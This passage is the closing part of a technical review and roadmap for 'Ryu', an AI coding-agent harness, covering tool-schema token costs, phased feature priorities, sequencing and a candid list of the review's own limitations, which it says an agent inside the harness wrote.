- **The cost framing was wrong.** Schemas live in the cached prefix, so on a caching backend the whole 48-tool block costs **~$0.23/100 turns**. A 12-tool core saves $0.16/100 turns — while each schema-miss costs $0.025 **and 6.4s p50 latency**, at a measured ~2 misses/session. **As a cost optimization this is approximately a wash, and a latency regression.**
- **The real justification is H1.** On uncached backends — OpenRouter free models and local models, which mostly do not honor `cache_control` (`backends.py:255`) — the same block bills **10× more**, and a 7,570-token / 48-option decision surface is a *quality* problem for a 30B model, not merely a cost one. **H2 is a prerequisite for H1's models being usable, not a cost saving. Success metric: task completion rate on a 30B-class free model, not tokens saved.**
- **Design constraint the original item missed:** hiding a schema hides the tool's *existence*, and the measured consequence is not a polite request for the schema — it is **silent fallback to `bash`**. Evidence: `tool_help`, the tool that exists for progressive disclosure, has been called **0 times in 4,335 calls**; and `search_files` is bypassed in favor of `bash grep` **80% of the time while fully visible**. Therefore: **keep a complete name+purpose index resident (~600 tok) at all times; lazy-load arguments only.** Hiding arguments is safe; hiding existence is not.
- **Select the core set by session-breadth, not call-volume.** By volume, `search_files` ranks 5th and `save` 15th; by fraction-of-sessions-touched, `save` is 7th and `search_files` 13th. Volume-ranking builds the wrong core.
- **Freeze the resident set per session.** An adaptive set that changes mid-session mutates the cached prefix and fights the project's best subsystem (cache-aware contiguous eviction).
- **Target:** ~2,900 tokens resident (−62%) with discovery preserved. **DoD:** measured with a real tokenizer; new `/stats` metric for *bypass rate* and *miss-to-bash conversion* (§ `tool-audit.md` R-T5) proving lazy loading did not silently push work into the shell; eval guard extended to assert tool *choice*, not just execution.

**H3. Harness hygiene & self-trust.** *The agent's ability to safely modify itself is the compounding asset; every leak here taxes all future work.* Consolidates §3.2–3.4. See task 11 for the itemized list — tiktoken as default (under-counting causes real overflow), `finish` post-install verification with auto-rollback, eval-scenario expansion beyond 7, `MODEL_ALIASES` global mutation, effort auto-close timeout, and the project-as-its-own-virtualenv hazard that already ate 18 files once.

---

### Phase 2 — Composability (make Ryu a first-class citizen of the operator's environment)

**H4. Scriptable UNIX citizen.** *Reframed from "headless/CI mode." The goal is not org pipelines; it is `|`.*
- `ryu -p "prompt"` reading stdin, writing stdout, with `--output-format json|stream-json|text` and a deterministic exit-code contract.
- The target use is composition: `git diff | ryu -p "review this" `, a pre-commit hook, a `Makefile` target, a `watch` loop, an `xargs` fan-out across repos. The GitHub Action is a *side effect* of getting this right, not the objective.
- **DoD:** ryu is usable in a shell pipeline with no TTY; JSON envelope is machine-parseable; exit codes are contractual and tested.

**H5. Parallel throughput — git worktree isolation.** Each dispatched subagent gets its own worktree; leader merges. Converts `FileClaimRegistry` (`agents.py:262-299`) from advisory to structural, killing the last-write-wins hazard where the conflict warning arrives *after* the write. **Hacker justification:** this is not a safety feature, it is a *throughput* feature — it is what makes "run twelve agents at once" actually pay off instead of producing twelve conflicting edits. Also fix blocking `agent_dispatch` (one slow agent stalls the batch).

**H6. Structured tool results.** `ToolResult(body, action, metadata, artifacts)` replacing `str` + magic prefixes. Kills the sentinel-hijack hazard (§1.1), enables streaming tool output, structured errors (fixing the `/stats` prefix-matching lie in §3.5), and typed artifacts. Prerequisite for H8. Lower user-visible payoff than H1–H5, but it is the substrate the rest sits on.

---

### Phase 3 — Sharpening

**H7. Self-instrumentation, not publication.** *Reframed from "publish benchmarks."*
- The org version of this item was a marketing asset (SWE-bench numbers for a README). The hacker version is a **feedback loop for the operator**: what did this session cost, what did eviction save, which model gave the best work-per-dollar, where did turns get wasted.
- Keep the context-manager A/B (cache-aware contiguous eviction vs. naive over a 200-turn session) because it is genuinely novel and it directly answers "is this harness earning its complexity." Ship it as an in-repo reproducible harness first, a publishable result second.
- Add **work-per-dollar tracking across the free-model ranking**, which turns H1's ranker from a one-shot probe into a continuously-improving router using real task outcomes rather than a synthetic 3-question battery.
- SWE-bench Verified: optional, run locally, publish honestly if run. **Not a gate on anything.**

**H8. Code navigation (LSP).** go-to-definition, find-references, diagnostics, rename via pyright/pylsp. `file_overview.py` already does AST work. Real value for the operator on large repos; graceful degradation when no server is installed. Blocked by H6.

### 6.3 Sequencing

```
NOW   H1 (free/local autonomy)  ──► the $0 agent actually works
      H2 (token floor <3k)      ──► every turn gets cheaper and smarter
      H3 (hygiene/self-trust)   ──► safe to keep self-modifying

NEXT  H4 (unix citizen)         ──► composes with everything you already use
      H5 (worktrees)            ──► parallel agents stop fighting each other
      H6 (structured results)   ──► substrate cleanup

LATER H7 (self-instrumentation) ──► prove the harness earns its complexity
      H8 (LSP)                  ──► navigate big repos like an IDE

NEVER MCP server · RBAC · OTel export · shared memory · SSO · hosted control plane
```

**Why H1 before H2** even though H2 helps H1: H2 is an optimization of a loop that, on free models, currently *dies at 3am*. Fix correctness before efficiency.

### 6.4 The strategic thesis

Ryu should not try to out-Claude-Code Claude Code, and it should not try to out-enterprise OpenHands. It should be **the harness that gives one operator the most autonomous work per dollar, on hardware they control, that no vendor can revoke.**

The wedge is **H1 + H2**: a 48-tool agentic loop with best-in-class context engineering, running overnight on free and local models at zero marginal cost, with a token floor small enough that cheap models stay coherent. Every funded competitor is structurally barred from building that — it cannibalizes their metering. The moat is not technical difficulty; it is **incentive incompatibility**, which is the most durable kind.

Ryu already had the parts. It just never connected them.

---

## Appendix: Review Limitations

Gaps in this analysis, stated plainly:

1. **No runtime execution against a live model.** All API paths were assessed by reading code and running tests with fake backends. Real-world loop behavior — recovery from malformed tool calls, long-session degradation, actual cache-hit rates — is **unverified**.
2. **No benchmark run.** No SWE-bench or Terminal-Bench executed. All quality claims are architectural inference, not measurement. This is the largest gap in the review.
3. **`tui.py` (5,867 LOC) reviewed only by targeted grep**, not read in full. TUI-specific bugs would be missed.
4. **Competitor comparisons rest on public documentation and general knowledge**, not source review. The comparison table is [Partially Unverified] for Kilo Code and Pi specifically, where I have the least direct evidence — I did not audit either codebase.
5. **No community signal.** Local repo only. No issues, PRs, forks, adoption data, or user reports. The "adoption blockers" are inferred from feature gaps versus competitors, not from observed user friction.
6. **Token measurements were static and one was wrong.** Figures originally came from character-count ÷ 4. Re-measuring the tool schemas with real tiktoken gave **7,570**, not the 9,855 published — chars/4 overstates by 23–34% on JSON. The `system_prompt.txt` ≈ 2,424 figure is still chars/4 and should be assumed similarly inflated. **Lesson: chars/4 is not a safe estimator for structured text**, and this review propagated that error into a roadmap item's justification before `tool-audit.md` caught it.
7. **Security assessment is not a penetration test.** I identified the absence of a permission gate and the weakness of regex blocklisting. I did not attempt exploitation, nor audit for injection paths in the plugin loader, patch application, or YAML parsing.
8. **Roadmap effort estimates are absent.** Sequencing reflects dependency order and severity, not engineering cost, which I cannot estimate without knowing team size.
9. **I got the `freebie` verdict wrong on the first pass, and the error was structural.** I scored a subsystem as "questionable priority" against an *enterprise adoption* objective function that I had assumed rather than derived. Under the correct objective — operator leverage — the same code is the project's strongest asset. Two lessons, both generalizable: (a) a review that does not state its objective function will silently import one, usually the most conventional one available; (b) I measured LOC-share (~9% of non-TUI code) and treated it as evidence of misallocation without first checking whether the subsystem was *wired in* — the actual defect, a dead flag, was invisible to the metric I chose. The retraction is recorded inline at §2c and §4 rather than quietly edited out.
10. **The rejections in §6.1 are the highest-variance claims in this review.** Cutting MCP is a bet that ecosystem lock-in matters less than token economy and operator leverage. If a large fraction of real users turn out to want Playwright/Postgres/Sentry integrations more than free-model autonomy, that call is wrong and should be revisited via the narrow mitigation stated in §6.1 (thin lazy client, never a server). I have no user data — see gap 5 — so this is reasoning from first principles about incentives, not from evidence about demand.
11. **The free-model measurement is n=5, single machine, single point in time.** Median 262k context, all tool-capable. Free-tier availability is volatile; a ranking taken next month could differ substantially. H1's design should not hard-code the assumption that free models have large context windows.
12. **Bias disclosure:** this review was produced by an agent running inside the harness under review, with access to that harness's own project memory. Memory entries authored during prior development shaped which subsystems I examined first. I have tried to verify every claim against source, but selection bias in *what* I examined is real and unquantified.
